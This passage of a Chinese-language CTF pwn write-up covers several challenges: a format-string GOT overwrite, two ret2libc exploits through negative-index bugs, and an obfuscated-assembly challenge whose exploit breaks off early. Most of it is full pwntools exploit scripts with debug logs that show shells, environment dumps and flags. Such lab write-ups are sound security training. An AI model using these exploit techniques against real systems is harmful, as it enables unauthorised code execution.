    )

    sendline(payload)

    sendline(b"/bin/sh\x00")

    interactive()


if __name__ == "__main__":
    main()
```

输出如下：

```bash
❯ python exp.py
[*] '/home/halfcity/Desktop/function/one'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
[+] Opening connection to 127.0.0.1 on port 43131: Done
[DEBUG] Received 0x16 bytes:
    b'=== OLDLOG ===\n'
    b'Input: '
[*] sending payload: %49$p
/home/halfcity/Desktop/function/exp.py:33: BytesWarning: Text is not bytes; assuming ASCII, no guarantees. See https://docs.pwntools.com/#bytes
  io.sendline(data)
[DEBUG] Sent 0x6 bytes:
    b'%49$p\n'
[+] payload sent
[DEBUG] Received 0x16 bytes:
    b'0x7fc456820840\n'
    b'Input: '
[+] leak = 0x7fc456820840
[+] libc = 0x7fc456800000
[+] system = 0x7fc4568453a0
[*] sending payload: b'%160c%17$lln%36c%18$hhn%143c%19$hhnccc%20$hhn%41c%21$hhn%5c%22$hhnaaaaba(\x10`\x00\x00\x00\x00\x00,\x10`\x00\x00\x00\x00\x00)\x10`\x00\x00\x00\x00\x00+\x10`\x00\x00\x00\x00\x00-\x10`\x00\x00\x00\x00\x00*\x10`\x00\x00\x00\x00\x00'
[DEBUG] Sent 0x79 bytes:
    00000000  25 31 36 30  63 25 31 37  24 6c 6c 6e  25 33 36 63  │%160│c%17│$lln│%36c│
    00000010  25 31 38 24  68 68 6e 25  31 34 33 63  25 31 39 24  │%18$│hhn%│143c│%19$│
    00000020  68 68 6e 63  63 63 25 32  30 24 68 68  6e 25 34 31  │hhnc│cc%2│0$hh│n%41│
    00000030  63 25 32 31  24 68 68 6e  25 35 63 25  32 32 24 68  │c%21│$hhn│%5c%│22$h│
    00000040  68 6e 61 61  61 61 62 61  28 10 60 00  00 00 00 00  │hnaa│aaba│(·`·│····│
    00000050  2c 10 60 00  00 00 00 00  29 10 60 00  00 00 00 00  │,·`·│····│)·`·│····│
    00000060  2b 10 60 00  00 00 00 00  2d 10 60 00  00 00 00 00  │+·`·│····│-·`·│····│
    00000070  2a 10 60 00  00 00 00 00  0a                        │*·`·│····│·│
    00000079
[+] payload sent
[*] sending payload: b'/bin/sh\x00'
[DEBUG] Sent 0x9 bytes:
    00000000  2f 62 69 6e  2f 73 68 00  0a                        │/bin│/sh·│·│
    00000009
[+] payload sent
[*] try to interactive with target...
[*] Switching to interactive mode
[DEBUG] Received 0x195 bytes:
    00000000  20 20 20 20  20 20 20 20  20 20 20 20  20 20 20 20  │    │    │    │    │
    *
    00000090  20 20 20 20  20 20 20 20  20 20 20 20  20 20 20 ff  │    │    │    │   ·│
    000000a0  20 20 20 20  20 20 20 20  20 20 20 20  20 20 20 20  │    │    │    │    │
    *
    000000c0  20 20 20 78  20 20 20 20  20 20 20 20  20 20 20 20  │   x│    │    │    │
    000000d0  20 20 20 20  20 20 20 20  20 20 20 20  20 20 20 20  │    │    │    │    │
    *
    00000150  20 20 60 63  63 63 20 20  20 20 20 20  20 20 20 20  │  `c│cc  │    │    │
    00000160  20 20 20 20  20 20 20 20  20 20 20 20  20 20 20 20  │    │    │    │    │
    00000170  20 20 20 20  20 20 20 20  20 20 20 20  20 20 00 20  │    │    │    │  · │
    00000180  20 20 20 0e  61 61 61 61  62 61 28 10  60 0a 49 6e  │   ·│aaaa│ba(·│`·In│
    00000190  70 75 74 3a  20                                     │put:│ │
    00000195
                                                                                                                                                               \xff                                   x                                                                                                                                              `ccc                                        \x00    \x0eaaaaba(\x10`
Input: $ ls
[DEBUG] Sent 0x3 bytes:
    b'ls\n'
[DEBUG] Received 0x7 bytes:
    b'oldlog\n'
oldlog
$ pwd
[DEBUG] Sent 0x4 bytes:
    b'pwd\n'
[DEBUG] Received 0x5 bytes:
    b'/app\n'
/app
$ cat /flag
[DEBUG] Sent 0xa bytes:
    b'cat /flag\n'
[DEBUG] Received 0x26 bytes:
    b'flag{test_flag_please_set_GZCTF_FLAG}\n'
flag{test_flag_please_set_GZCTF_FLAG}
$ env
[DEBUG] Sent 0x4 bytes:
    b'env\n'
[DEBUG] Received 0x2de bytes:
    b'KUBERNETES_SERVICE_PORT=443\n'
    b'KUBERNETES_PORT=tcp://10.96.0.1:443\n'
    b'MAIL=/var/mail/ctf\n'
    b'USER=ctf\n'
    b'HOSTNAME=ret2shell-15-207-1796645788\n'
    b'SOCAT_PEERADDR=100.97.40.101\n'
    b'HOME=/home/ctf\n'
    b'SOCAT_PEERPORT=32806\n'
    b'SOCAT_SOCKADDR=100.68.136.49\n'
    b'SOCAT_VERSION=1.7.3.1\n'
    b'SOCAT_SOCKPORT=9999\n'
    b'LOGNAME=ctf\n'
    b'KUBERNETES_PORT_443_TCP_ADDR=10.96.0.1\n'
    b'PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/snap/bin\n'
    b'KUBERNETES_PORT_443_TCP_PORT=443\n'
    b'KUBERNETES_PORT_443_TCP_PROTO=tcp\n'
    b'DEBIAN_FRONTEND=noninteractive\n'
    b'SHELL=/bin/sh\n'
    b'KUBERNETES_SERVICE_PORT_HTTPS=443\n'
    b'KUBERNETES_PORT_443_TCP=tcp://10.96.0.1:443\n'
    b'KUBERNETES_SERVICE_HOST=10.96.0.1\n'
    b'PWD=/app\n'
    b'SOCAT_PID=27\n'
    b'SOCAT_PPID=10\n'
    b'FLAG=flag{5M@Rt_IE4rNiNG-modUI3_WItH1n_AUTOm@Tlon5c8}\n'
KUBERNETES_SERVICE_PORT=443
KUBERNETES_PORT=tcp://10.96.0.1:443
MAIL=/var/mail/ctf
USER=ctf
HOSTNAME=ret2shell-15-207-1796645788
SOCAT_PEERADDR=100.97.40.101
HOME=/home/ctf
SOCAT_PEERPORT=32806
SOCAT_SOCKADDR=100.68.136.49
SOCAT_VERSION=1.7.3.1
SOCAT_SOCKPORT=9999
LOGNAME=ctf
KUBERNETES_PORT_443_TCP_ADDR=10.96.0.1
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/snap/bin
KUBERNETES_PORT_443_TCP_PORT=443
KUBERNETES_PORT_443_TCP_PROTO=tcp
DEBIAN_FRONTEND=noninteractive
SHELL=/bin/sh
KUBERNETES_SERVICE_PORT_HTTPS=443
KUBERNETES_PORT_443_TCP=tcp://10.96.0.1:443
KUBERNETES_SERVICE_HOST=10.96.0.1
PWD=/app
SOCAT_PID=27
SOCAT_PPID=10
FLAG=flag{5M@Rt_IE4rNiNG-modUI3_WItH1n_AUTOm@Tlon5c8}
$
```

```txt
flag{5M@Rt_IE4rNiNG-modUI3_WItH1n_AUTOm@Tlon5c8}
```

### **[中等]这登录怎么又崩了**

```bash
❯ checksec redrock-array
[*] '/home/halfcity/Desktop/login/redrock-array'
    Arch:       amd64-64-little
    RELRO:      No RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    RUNPATH:    b'$ORIGIN'
    Stripped:   No
    Debuginfo:  Yes
```



![](https://img.halfcity.top/2026/12/14/e67f719300d14e499be53dca06995fad.avif)

利用链比较清晰，先泄露 puts 的地址算 libc 的基址，然后通过溢出 ret2libc。

这里有一行溢出：

```c
n = read(fd: 0, buf: name, nbytes: 0x58u);
```



![](https://img.halfcity.top/2026/12/14/a4dc50310c34ca2ca832670832260631.avif)

![](https://img.halfcity.top/2026/12/14/18138e3246a822f2b0831d0f341d5e6a.avif)

其中 slot 在 main 中被初始化为 puts 的地址：

```c
leak_slot[0] = get_puts_addr();
```

而这里：

```c
void __cdecl login_account()
{
  char password[32]; // [rsp+0h] [rbp-50h] BYREF
  char line[32]; // [rsp+20h] [rbp-30h] BYREF
  int idx; // [rsp+40h] [rbp-10h]
  int id; // [rsp+44h] [rbp-Ch]
  ssize_t n; // [rsp+48h] [rbp-8h]

  printf(format: "ID: ");
  n = read(fd: 0, buf: line, nbytes: 0x1Fu);
  if ( n > 0 )
  {
    line[n] = 0;
    id = atoi(nptr: line);
    printf(format: "Password: ");
    n = read(fd: 0, buf: password, nbytes: 0x1Fu);
    if ( n > 0 )
    {
      password[n] = 0;
      if ( password[n - 1] == 10 )
        password[n - 1] = 0;
      idx = id - 1;
      if ( !strcmp(s1: password, s2: &passwords[16 * id - 16]) )
        printf(format: "Welcome, %s\n", (const char *)(32LL * idx + 0x4034C0));
      else
        puts(s: "Wrong password.");
    }
  }
}
```

错误地使用了 `idx = id - 1` 来索引地址，导致会出现 id 变为负数，刚好对应 slot 的地址。

有了 libc 的基址后面就可以利用前面的溢出构造 ROP 了。

#### EXP

```py
from pwn import *

exe = ELF("./pwn_patched")
libc = ELF("./libc.so.6")

context.binary = exe
context.arch = "amd64"
context.gdb_binary = "pwndbg"
context.log_level = "debug"

def conn():
    if args.LOCAL:
        r = process([exe.path])
        if args.GDB:
            gdb.attach(r)
    else:
        r = remote("127.0.0.1", 38069)

    return r

io = conn()

def send(data):
    global io

    log.info(f"sending payload: {data}")
    io.send(data)
    log.success("payload sent")

def sendline(data):
    global io

    log.info(f"sending payload: {data}")
    io.sendline(data)
    log.success("payload sent")

def interactive():
    global io

    log.info("try to interactive with target...")
    io.interactive()

def main():
    global io

    io.sendlineafter(b'redrock> ', b'2')
    io.sendlineafter(b'ID: ', b'0')
    io.sendlineafter(b'Password: ', b'')

    io.recvuntil(b'Welcome, ')
    leak = io.recvuntil(b'\n', drop=True)
    puts_addr = u64(leak.ljust(8, b'\x00'))
    libc_base = puts_addr - libc.sym['puts']

    log.success(f'puts = {hex(puts_addr)}')
    log.success(f'libc_base = {hex(libc_base)}')

    system = libc_base + libc.sym['system']
    binsh  = libc_base + next(libc.search(b'/bin/sh'))
    rop_libc = ROP(libc)
    pop_rdi  = libc_base + rop_libc.find_gadget(['pop rdi', 'ret']).address
    ret      = libc_base + rop_libc.find_gadget(['ret']).address

    payload  = b'A' * 0x38
    payload += p64(pop_rdi)
    payload += p64(binsh)
    payload += p64(ret)
    payload += p64(system)

    io.sendlineafter(b'redrock> ', b'1')
    io.sendlineafter(b'Password: ', b'x')
    io.sendafter(b'Name: ', payload)

    interactive()


if __name__ == "__main__":
    main()
```

输出如下：

```bash
❯ python exp.py
[*] '/home/halfcity/Desktop/login/pwn_patched'
    Arch:       amd64-64-little
    RELRO:      No RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    RUNPATH:    b'.'
    Stripped:   No
    Debuginfo:  Yes
[*] '/home/halfcity/Desktop/login/libc.so.6'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
[+] Opening connection to 127.0.0.1 on port 38069: Done
[DEBUG] Received 0xd0 bytes:
    b'========================================\n'
    b'        Redrock Login System v2.0\n'
    b'      "By the name of Redrock, guard this fire"\n'
    b'========================================\n'
    b'  1. Register\n'
    b'  2. Login\n'
    b'  3. Exit\n'
    b'redrock> '
[DEBUG] Sent 0x2 bytes:
    b'2\n'
[DEBUG] Received 0x4 bytes:
    b'ID: '
[DEBUG] Sent 0x2 bytes:
    b'0\n'
[DEBUG] Received 0xa bytes:
    b'Password: '
[DEBUG] Sent 0x1 bytes:
    b'\n'
[DEBUG] Received 0x19 bytes:
    00000000  57 65 6c 63  6f 6d 65 2c  20 a0 f6 c6  ca 6c 7f 0a  │Welc│ome,│ ···│·l··│
    00000010  72 65 64 72  6f 63 6b 3e  20                        │redr│ock>│ │
    00000019
[+] puts = 0x7f6ccac6f6a0
[+] libc_base = 0x7f6ccac00000
[*] Loaded 171 cached gadgets for './libc.so.6'
[DEBUG] Sent 0x2 bytes:
    b'1\n'
[DEBUG] Received 0xa bytes:
    b'Password: '
[DEBUG] Sent 0x2 bytes:
    b'x\n'
[DEBUG] Received 0x6 bytes:
    b'Name: '
[DEBUG] Sent 0x58 bytes:
    00000000  41 41 41 41  41 41 41 41  41 41 41 41  41 41 41 41  │AAAA│AAAA│AAAA│AAAA│
    *
    00000030  41 41 41 41  41 41 41 41  12 11 c2 ca  6c 7f 00 00  │AAAA│AAAA│····│l···│
    00000040  57 ce d8 ca  6c 7f 00 00  37 09 c0 ca  6c 7f 00 00  │W···│l···│7···│l···│
    00000050  a0 53 c4 ca  6c 7f 00 00                            │·S··│l···│
    00000058
[*] try to interactive with target...
[*] Switching to interactive mode
[DEBUG] Received 0x39 bytes:
    b'Registered. ID: 1, Name: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\n'
Registered. ID: 1, Name: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
$ env
[DEBUG] Sent 0x4 bytes:
    b'env\n'
[DEBUG] Received 0x282 bytes:
    b'KUBERNETES_PORT=tcp://10.96.0.1:443\n'
    b'KUBERNETES_SERVICE_PORT=443\n'
    b'HOSTNAME=ret2shell-43-207-1796910593\n'
    b'SOCAT_PEERADDR=100.97.40.109\n'
    b'HOME=/root\n'
    b'OLDPWD=/app\n'
    b'SOCAT_PEERPORT=53402\n'
    b'SOCAT_SOCKADDR=100.68.136.8\n'
    b'SOCAT_VERSION=1.7.4.1\n'
    b'SOCAT_SOCKPORT=10002\n'
    b'KUBERNETES_PORT_443_TCP_ADDR=10.96.0.1\n'
    b'PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\n'
    b'KUBERNETES_PORT_443_TCP_PORT=443\n'
    b'KUBERNETES_PORT_443_TCP_PROTO=tcp\n'
    b'DEBIAN_FRONTEND=noninteractive\n'
    b'KUBERNETES_PORT_443_TCP=tcp://10.96.0.1:443\n'
    b'KUBERNETES_SERVICE_PORT_HTTPS=443\n'
    b'KUBERNETES_SERVICE_HOST=10.96.0.1\n'
    b'PWD=/app\n'
    b'SOCAT_PID=7\n'
    b'SOCAT_PPID=1\n'
    b'FLAG=flag{27d049e5-3386-8380-bf1e-3435f216f6b5}\n'
KUBERNETES_PORT=tcp://10.96.0.1:443
KUBERNETES_SERVICE_PORT=443
HOSTNAME=ret2shell-43-207-1796910593
SOCAT_PEERADDR=100.97.40.109
HOME=/root
OLDPWD=/app
SOCAT_PEERPORT=53402
SOCAT_SOCKADDR=100.68.136.8
SOCAT_VERSION=1.7.4.1
SOCAT_SOCKPORT=10002
KUBERNETES_PORT_443_TCP_ADDR=10.96.0.1
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
KUBERNETES_PORT_443_TCP_PORT=443
KUBERNETES_PORT_443_TCP_PROTO=tcp
DEBIAN_FRONTEND=noninteractive
KUBERNETES_PORT_443_TCP=tcp://10.96.0.1:443
KUBERNETES_SERVICE_PORT_HTTPS=443
KUBERNETES_SERVICE_HOST=10.96.0.1
PWD=/app
SOCAT_PID=7
SOCAT_PPID=1
FLAG=flag{27d049e5-3386-8380-bf1e-3435f216f6b5}
$
```

```txt
flag{27d049e5-3386-8380-bf1e-3435f216f6b5}
```

### **[中等]账户管理器的日常**

```bash
❯ checksec pwn_patched
[*] '/home/halfcity/Desktop/admin/pwn_patched'
    Arch:       amd64-64-little
    RELRO:      No RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    RUNPATH:    b'.'
    Stripped:   No
    Debuginfo:  Yes
```

![](https://img.halfcity.top/2026/12/14/03dfb4905ee9818a7dda7fd7e9ee2ad5.avif)

```c
void __cdecl edit_account()
{
  char line[40]; // [rsp+0h] [rbp-40h] BYREF
  char *slot; // [rsp+28h] [rbp-18h]
  int idx; // [rsp+30h] [rbp-10h]
  int id; // [rsp+34h] [rbp-Ch]
  ssize_t n; // [rsp+38h] [rbp-8h]

  printf(format: "ID: ");
  n = read(fd: 0, buf: line, nbytes: 0x1Fu);
  if ( n > 0 )
  {
    line[n] = 0;
    id = atoi(nptr: line);
    idx = id - 1;
    printf(format: "New name: ");
    slot = account_slot(idx: idx);
    n = read(fd: 0, buf: slot, nbytes: 0x1Fu);
    if ( n > 0 )
    {
      if ( slot[n - 1] == '\n' )
        slot[n - 1] = 0;
      puts(s: "Name updated.");
    }
  }
}

char *__cdecl account_slot(int idx)
{
  return (char *)(32LL * idx + 0x4034B8);
}
```

这里依旧使用了危险的索引方式，同时 id 在获取时没有正确过滤负数，导致可以实现任意地址写。

![](https://img.halfcity.top/2026/12/14/e129feb7b5e328fb188854187d0a8d68.avif)

观察一下 .bss 段的布局可以发现，我们可以完美地控制 name_length 的值，这可以控制 register 函数中发生栈溢出。

随后我们通过 ROP 打印 puts 的地址进而得到 libc 的基址，最后 re2libc。

这里有一些可用的 gadgets：

![](https://img.halfcity.top/2026/12/14/af278c46d802f5c9785c747b8d947097.avif)

检查一下溢出的偏移：

![](https://img.halfcity.top/2026/12/14/6f5872d33ee8a1ab038bd364486ba3da.avif)

一切准备就绪，最后理一遍利用思路。

先通过 edit 任意写创造缓冲区溢出，然后通过 puts 泄露基址，最后回到 main 中重走一遍溢出 ret2libc。

#### EXP

```py
from pwn import *

exe = ELF("./pwn_patched")
libc = ELF("./libc.so.6")

context.binary = exe
context.arch = "amd64"
context.gdb_binary = "pwndbg"
context.log_level = "debug"

def conn():
    if args.LOCAL:
        r = process([exe.path])
        if args.GDB:
            gdb.attach(r)
    else:
        r = remote("addr", 1337)

    return r

io = conn()

def send(data):
    global io

    log.info(f"sending payload: {data}")
    io.send(data)
    log.success("payload sent")

def sendline(data):
    global io

    log.info(f"sending payload: {data}")
    io.sendline(data)
    log.success("payload sent")

def interactive():
    global io

    log.info("try to interactive with target...")
    io.interactive()

def make_overflow():
    global io

    io.recvuntil(b'Choice: ')
    io.sendline(b'2')

    io.recvuntil(b'ID: ')
    io.sendline(b'0')

    io.recvuntil(b'New name: ')
    io.send(b'\x00\x01\x00\x00' + b'A' * 27)

def main():
    global io

    make_overflow()

    io.recvuntil(b'Choice: ')

    pop_rdi = 0x4013E8
    ret = 0x4013EA

    payload1 = b'A' * 0x38
    payload1 += p64(pop_rdi)
    payload1 += p64(exe.got['puts'])
    payload1 += p64(exe.plt['puts'])
    payload1 += p64(0x4010F4)

    io.sendline(b'1')
    io.recvuntil(b'Name: ')
    io.sendline(payload1)

    io.recvuntil(b'Registered. ID: ')
    io.recvline() # clean

    leak = u64(io.recv(6).ljust(8, b'\x00'))
    log.success(f'puts leak = {hex(leak)}')

    libc_base = leak - libc.sym['puts']
    system = libc_base + libc.sym['system']
    binsh = libc_base + next(libc.search(b'/bin/sh'))

    log.success(f'libc base = {hex(libc_base)}')
    log.success(f'system    = {hex(system)}')
    log.success(f'/bin/sh   = {hex(binsh)}')

    io.recvline() # clean

    make_overflow()

    io.recvuntil(b'Choice: ')

    payload2 = b'A' * 0x38
    payload2 += p64(ret)
    payload2 += p64(pop_rdi)
    payload2 += p64(binsh)
    payload2 += p64(system)

    io.sendline(b'1')
    io.recvuntil(b'Name: ')
    io.sendline(payload2)

    interactive()


if __name__ == "__main__":
    main()
```

输出如下：

```bash
❯ python exp.py
[*] '/home/halfcity/Desktop/admin/pwn_patched'
    Arch:       amd64-64-little
    RELRO:      No RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    RUNPATH:    b'.'
    Stripped:   No
    Debuginfo:  Yes
[*] '/home/halfcity/Desktop/admin/libc.so.6'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
[+] Opening connection to 127.0.0.1 on port 39383: Done
[DEBUG] Received 0xc7 bytes:
    b'========================================\n'
    b'        Redrock Account Manager\n'
    b'  "By the name of Redrock, guard this fire"\n'
    b'========================================\n'
    b'1. Register\n'
    b'2. Edit name\n'
    b'3. Exit\n'
    b'Choice: '
[DEBUG] Sent 0x2 bytes:
    b'2\n'
[DEBUG] Received 0x4 bytes:
    b'ID: '
[DEBUG] Sent 0x2 bytes:
    b'0\n'
[DEBUG] Received 0xa bytes:
    b'New name: '
[DEBUG] Sent 0x1f bytes:
    00000000  00 01 00 00  41 41 41 41  41 41 41 41  41 41 41 41  │····│AAAA│AAAA│AAAA│
    00000010  41 41 41 41  41 41 41 41  41 41 41 41  41 41 41     │AAAA│AAAA│AAAA│AAA│
    0000001f
[DEBUG] Received 0x37 bytes:
    b'Name updated.\n'
    b'1. Register\n'
    b'2. Edit name\n'
    b'3. Exit\n'
    b'Choice: '
[DEBUG] Sent 0x2 bytes:
    b'1\n'
[DEBUG] Received 0x6 bytes:
    b'Name: '
[DEBUG] Sent 0x59 bytes:
    00000000  41 41 41 41  41 41 41 41  41 41 41 41  41 41 41 41  │AAAA│AAAA│AAAA│AAAA│
    *
    00000030  41 41 41 41  41 41 41 41  e8 13 40 00  00 00 00 00  │AAAA│AAAA│··@·│····│
    00000040  48 34 40 00  00 00 00 00  40 10 40 00  00 00 00 00  │H4@·│····│@·@·│····│
    00000050  f4 10 40 00  00 00 00 00  0a                        │··@·│····│·│
    00000059
[DEBUG] Received 0xe9 bytes:
    00000000  52 65 67 69  73 74 65 72  65 64 2e 20  49 44 3a 20  │Regi│ster│ed. │ID: │
    00000010  31 2c 20 4e  61 6d 65 3a  20 41 41 41  41 41 41 41  │1, N│ame:│ AAA│AAAA│
    00000020  41 41 41 41  41 41 41 41  41 41 41 41  41 41 41 41  │AAAA│AAAA│AAAA│AAAA│
    00000030  41 41 41 41  41 41 41 41  0a a0 f6 26  47 91 7f 0a  │AAAA│AAAA│···&│G···│
    00000040  3d 3d 3d 3d  3d 3d 3d 3d  3d 3d 3d 3d  3d 3d 3d 3d  │====│====│====│====│
    *
    00000060  3d 3d 3d 3d  3d 3d 3d 3d  0a 20 20 20  20 20 20 20  │====│====│·   │    │
    00000070  20 52 65 64  72 6f 63 6b  20 41 63 63  6f 75 6e 74  │ Red│rock│ Acc│ount│
    00000080  20 4d 61 6e  61 67 65 72  0a 20 20 22  42 79 20 74  │ Man│ager│·  "│By t│
    00000090  68 65 20 6e  61 6d 65 20  6f 66 20 52  65 64 72 6f  │he n│ame │of R│edro│
    000000a0  63 6b 2c 20  67 75 61 72  64 20 74 68  69 73 20 66  │ck, │guar│d th│is f│
    000000b0  69 72 65 22  0a 3d 3d 3d  3d 3d 3d 3d  3d 3d 3d 3d  │ire"│·===│====│====│
    000000c0  3d 3d 3d 3d  3d 3d 3d 3d  3d 3d 3d 3d  3d 3d 3d 3d  │====│====│====│====│
    000000d0  3d 3d 3d 3d  3d 3d 3d 3d  3d 3d 3d 3d  3d 0a 31 2e  │====│====│====│=·1.│
    000000e0  20 52 65 67  69 73 74 65  72                        │ Reg│iste│r│
    000000e9
[+] puts leak = 0x7f914726f6a0
[+] libc base = 0x7f9147200000
[+] system    = 0x7f91472453a0
[+] /bin/sh   = 0x7f914738ce57
[DEBUG] Received 0x1e bytes:
    b'\n'
    b'2. Edit name\n'
    b'3. Exit\n'
    b'Choice: '
[DEBUG] Sent 0x2 bytes:
    b'2\n'
[DEBUG] Received 0x4 bytes:
    b'ID: '
[DEBUG] Sent 0x2 bytes:
    b'0\n'
[DEBUG] Received 0xa bytes:
    b'New name: '
[DEBUG] Sent 0x1f bytes:
    00000000  00 01 00 00  41 41 41 41  41 41 41 41  41 41 41 41  │····│AAAA│AAAA│AAAA│
    00000010  41 41 41 41  41 41 41 41  41 41 41 41  41 41 41     │AAAA│AAAA│AAAA│AAA│
    0000001f
[DEBUG] Received 0x37 bytes:
    b'Name updated.\n'
    b'1. Register\n'
    b'2. Edit name\n'
    b'3. Exit\n'
    b'Choice: '
[DEBUG] Sent 0x2 bytes:
    b'1\n'
[DEBUG] Received 0x6 bytes:
    b'Name: '
[DEBUG] Sent 0x59 bytes:
    00000000  41 41 41 41  41 41 41 41  41 41 41 41  41 41 41 41  │AAAA│AAAA│AAAA│AAAA│
    *
    00000030  41 41 41 41  41 41 41 41  ea 13 40 00  00 00 00 00  │AAAA│AAAA│··@·│····│
    00000040  e8 13 40 00  00 00 00 00  57 ce 38 47  91 7f 00 00  │··@·│····│W·8G│····│
    00000050  a0 53 24 47  91 7f 00 00  0a                        │·S$G│····│·│
    00000059
[*] try to interactive with target...
[*] Switching to interactive mode
[DEBUG] Received 0x39 bytes:
    b'Registered. ID: 2, Name: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\n'
Registered. ID: 2, Name: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
$ env
[DEBUG] Sent 0x4 bytes:
    b'env\n'
[DEBUG] Received 0x283 bytes:
    b'KUBERNETES_SERVICE_PORT=443\n'
    b'KUBERNETES_PORT=tcp://10.96.0.1:443\n'
    b'HOSTNAME=ret2shell-44-207-1796968650\n'
    b'SOCAT_PEERADDR=100.97.40.109\n'
    b'HOME=/root\n'
    b'OLDPWD=/app\n'
    b'SOCAT_PEERPORT=35276\n'
    b'SOCAT_SOCKADDR=100.68.136.43\n'
    b'SOCAT_VERSION=1.7.4.1\n'
    b'SOCAT_SOCKPORT=10002\n'
    b'KUBERNETES_PORT_443_TCP_ADDR=10.96.0.1\n'
    b'PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\n'
    b'KUBERNETES_PORT_443_TCP_PORT=443\n'
    b'KUBERNETES_PORT_443_TCP_PROTO=tcp\n'
    b'DEBIAN_FRONTEND=noninteractive\n'
    b'KUBERNETES_SERVICE_PORT_HTTPS=443\n'
    b'KUBERNETES_PORT_443_TCP=tcp://10.96.0.1:443\n'
    b'KUBERNETES_SERVICE_HOST=10.96.0.1\n'
    b'PWD=/app\n'
    b'SOCAT_PID=7\n'
    b'SOCAT_PPID=1\n'
    b'FLAG=flag{e3112d1d-60e8-4006-1ce5-d75f8946bdb4}\n'
KUBERNETES_SERVICE_PORT=443
KUBERNETES_PORT=tcp://10.96.0.1:443
HOSTNAME=ret2shell-44-207-1796968650
SOCAT_PEERADDR=100.97.40.109
HOME=/root
OLDPWD=/app
SOCAT_PEERPORT=35276
SOCAT_SOCKADDR=100.68.136.43
SOCAT_VERSION=1.7.4.1
SOCAT_SOCKPORT=10002
KUBERNETES_PORT_443_TCP_ADDR=10.96.0.1
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
KUBERNETES_PORT_443_TCP_PORT=443
KUBERNETES_PORT_443_TCP_PROTO=tcp
DEBIAN_FRONTEND=noninteractive
KUBERNETES_SERVICE_PORT_HTTPS=443
KUBERNETES_PORT_443_TCP=tcp://10.96.0.1:443
KUBERNETES_SERVICE_HOST=10.96.0.1
PWD=/app
SOCAT_PID=7
SOCAT_PPID=1
FLAG=flag{e3112d1d-60e8-4006-1ce5-d75f8946bdb4}
$
```

```txt
flag{e3112d1d-60e8-4006-1ce5-d75f8946bdb4}
```

### **[困难]脑子里有反汇编不是耍赖吗**

> 来感受汇编的力量！
>
> 出题人：qop

![](https://img.halfcity.top/2026/12/14/89c95d508dd96ac461f4dac7b940ea5f.avif)

```bash
❯ checksec chal
[*] '/home/halfcity/Desktop/asm/chal'
    Arch:       amd64-64-little
    RELRO:      No RELRO
    Stack:      No canary found
    NX:         NX unknown - GNU_STACK missing
    PIE:        No PIE (0x400000)
    Stack:      Executable
    RWX:        Has RWX segments
```

![](https://img.halfcity.top/2026/12/14/39ca42ce344d65f8add36e0bbf912967.avif)

程序意外的小，应该是汇编写的，但是观察这写法如果是汇编写的话又有点太老实了。

虽然结构完整但是无法识别函数结构，看样子是加花了。

花指令的核心是跳转到指令中间，而这里就是是经典的 xor + jz 花指令：

```asm
.text:0000000000401000 31 C9                              xor     ecx, ecx
.text:0000000000401002 74 01                              jz      short near ptr loc_401004+1
.text:0000000000401004
.text:0000000000401004                    loc_401004:                             ; CODE XREF: .text:0000000000401002↑j
.text:0000000000401004 E8 55 48 89 E5                     call    near ptr 0FFFFFFFFE5C9585Eh
```

常见的还有 `jnx + jx` 型和 `call + ret` 型等。

虽然说不要改，那我们肯定是要叛逆一手。

我们简单去除一下花指令并重新声明函数：

![](https://img.halfcity.top/2026/12/14/b89fc1a4f11113da74d3d9c876aa41f9.avif)

![](https://img.halfcity.top/2026/12/14/01d188692a02de93c17cb535c0cf4601.avif)

下面也是一样：

![](https://img.halfcity.top/2026/12/14/c37c5ff7a3cbf1317d1d5c180d6552a0.avif)

来到入口：

![](https://img.halfcity.top/2026/12/14/6d9277db80db63ee80c0f01bc10af6bf.avif)

![](https://img.halfcity.top/2026/12/14/060b15a698e4a05f3f62c706d4dbdb31.avif)

ok，这里先接受我们的输入然后会将我们的输入视作字符并解码为 hex，这会破坏我们的 shellcode，所以全局的 buf 是无法使用的。

由于此函数可以无限重入并且程序没有 NX 同时还是无脑打印栈，我们可以先泄露栈的地址然后直接把 shellcode 放栈上。

这里运行错误的时候需要使用 pwndbg 调整一下偏移，由于比较繁琐这里简单贴一下：

![](https://img.halfcity.top/2026/12/14/5bda159f716230389f7bfabb14dc02a7.avif)

最后总结一下，先泄露上一个栈帧的 rbp 并基于 rbp 得到此栈帧中 buf 的地址。

由于我们已经将 shellcode 写入 buf 中，第二次直接跳转到 buf 执行即可。

#### EXP

```py
from pwn import *

exe = ELF("./chal")

context.binary = exe
context.arch = "amd64"
context.gdb_binary = "pwndbg"
context.log_level = "debug"

def conn():
    if args.LOCAL:
        r = process([exe.path])
        if args.GDB:
            gdb.attach(r)
    else:
        r = remote("127.0.0.1", 34155)

    return r

io = conn()

def send(data):
    global io

    log.info(f"sending payload: {data}")
    io.send(data)
    log.success("payload sent")

def sendline(data):
    global io

    log.info(f"sending payload: {data}")
    io.sendline(data)
    log.success("payload sent")

def interactive():
    global io

    log.info("try to interactive with target...")
    io.interactive()

def main():
    global io

    io.recvuntil(b'Say something: ')
    io.send(b'A')
